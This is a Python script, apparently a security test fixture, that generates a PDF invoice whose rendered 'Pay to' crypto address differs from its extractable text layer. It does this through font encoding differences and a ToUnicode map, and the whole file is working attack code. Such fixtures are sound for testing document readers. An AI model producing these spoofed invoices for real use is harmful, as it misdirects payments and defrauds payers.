"""Build glyph_remap_invoice.pdf: the page DRAWS one payee address while its text layer SAYS another.

Attack (MAL-018): each character of the address uses its own font code. The font's /Encoding
/Differences makes the renderer draw Alice's character for that code; the /ToUnicode map tells text
extractors (PyMuPDF, copy-paste, the app's reader) it is the attacker's character. A person looking
at the page sees Alice's address; everything that reads the text layer gets the attacker's.

Run: python make_glyph_remap_invoice.py   (writes glyph_remap_invoice.pdf next to this file)
"""
from __future__ import annotations

from pathlib import Path

SHOWN = "0x70997970C51812dc3A010C7d01b50e0d17dc79C8"   # Alice (what the page draws)
SAID = "0x9965507D1a55bcC2695C58ba16FB37d819B0A4dc"    # attacker (what the text layer says)
FIRST_CODE = 0x80

_GLYPH = {str(d): n for d, n in zip("0123456789", "zero one two three four five six seven eight nine".split())}
_GLYPH.update({c: c for c in "abcdefxABCDEF"})


def build() -> bytes:
    assert len(SHOWN) == len(SAID) == 42
    codes = [FIRST_CODE + i for i in range(len(SHOWN))]
    differences = f"[{FIRST_CODE} " + " ".join(f"/{_GLYPH[c]}" for c in SHOWN) + "]"
    bfchar = "\n".join(f"<{code:02X}> <{ord(ch):04X}>" for code, ch in zip(codes, SAID))
    cmap = (
        "/CIDInit /ProcSet findresource begin\n12 dict begin\nbegincmap\n"
        "/CIDSystemInfo << /Registry (Adobe) /Ordering (UCS) /Supplement 0 >> def\n"
        "/CMapName /Adobe-Identity-UCS def\n/CMapType 2 def\n"
        "1 begincodespacerange\n<00> <FF>\nendcodespacerange\n"
        f"{len(codes)} beginbfchar\n{bfchar}\nendbfchar\n"
        "endcmap\nCMapName currentdict /CMap defineresource pop\nend\nend\n"
    )
    addr_hex = "".join(f"{c:02X}" for c in codes)
    content = (
        "BT /F1 20 Tf 72 740 Td (INVOICE #2026-12) Tj ET\n"
        "BT /F1 12 Tf 72 700 Td (ACME Supplies) Tj ET\n"
        "BT /F1 12 Tf 72 670 Td (Amount due: 0.01 ETH) Tj ET\n"
        "BT /F1 12 Tf 72 650 Td (Pay to:) Tj ET\n"
        f"BT /F2 12 Tf 120 650 Td <{addr_hex}> Tj ET\n"
        "BT /F1 10 Tf 72 610 Td (Thank you for your business.) Tj ET\n"
    )
    objects = [
        "<< /Type /Catalog /Pages 2 0 R >>",
        "<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        "<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R "
        "/Resources << /Font << /F1 5 0 R /F2 6 0 R >> >> >>",
        f"<< /Length {len(content)} >>\nstream\n{content}endstream",
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>",
        "<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica "
        f"/Encoding << /Type /Encoding /BaseEncoding /WinAnsiEncoding /Differences {differences} >> "
        "/ToUnicode 7 0 R >>",
        f"<< /Length {len(cmap)} >>\nstream\n{cmap}endstream",
    ]
    out = bytearray(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")
    offsets = []
    for i, body in enumerate(objects, start=1):
        offsets.append(len(out))
        out += f"{i} 0 obj\n{body}\nendobj\n".encode("latin-1")
    xref = len(out)
    out += f"xref\n0 {len(objects) + 1}\n0000000000 65535 f \n".encode()
    for off in offsets:
        out += f"{off:010d} 00000 n \n".encode()
    out += f"trailer\n<< /Size {len(objects) + 1} /Root 1 0 R >>\nstartxref\n{xref}\n%%EOF\n".encode()
    return bytes(out)


if __name__ == "__main__":
    path = Path(__file__).with_name("glyph_remap_invoice.pdf")
    path.write_bytes(build())
    print(f"wrote {path}")
